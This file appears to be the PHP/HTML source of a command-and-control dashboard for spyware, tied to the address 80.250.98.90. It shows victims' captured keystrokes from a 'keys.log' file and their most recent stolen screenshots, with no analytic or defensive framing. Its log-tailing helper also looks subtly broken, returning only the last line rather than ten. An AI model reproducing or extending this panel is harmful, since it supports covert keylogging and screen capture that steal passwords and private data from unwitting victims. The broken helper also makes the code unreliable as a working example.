<!DOCTYPE html>
<html>
<head><title>C2 Dashboard - 80.250.98.90</title></head>
<body>
<h1>🎯 VMware C2 Control Panel</h1>
<div style="font-family:monospace;">
    <h3>📱 Active Sessions:</h3>
    <?php
    if(file_exists('keys.log')) {
        echo '<pre>Latest Keys: ' . htmlspecialchars(tailCustom('keys.log', 10)) . '</pre>';
    }
    echo '<h3>📸 Screenshots:</h3>';
    $screenshots = glob('screenshots/*.png');
    foreach(array_slice($screenshots, -5) as $img) {
        echo '<img src="' . $img . '" width="200" style="margin:5px;"><br>';
    }
    ?>
</div>
<?php
function tailCustom($filepath, $lines) {
    $buffer = 4096;
    $f = fopen($filepath, "rb");
    if (!$f || fseek($f, 0, SEEK_END) !== 0) return false;
    $pos = -1;
    $t = "\n";
    $data = '';
    $line_cnt = 0;
    while ($line_cnt < $lines + 1 && $pos > -($buffer * 2)) {
        fseek($f, $pos, SEEK_END);
        $data = fread($f, $buffer) . $data;
        $line_cnt += substr_count($data, $t);
        $pos -= $buffer;
    }
    fclose($f);
    return trim(substr($data, strrpos($data, $t)));
}
?>
</body>
</html>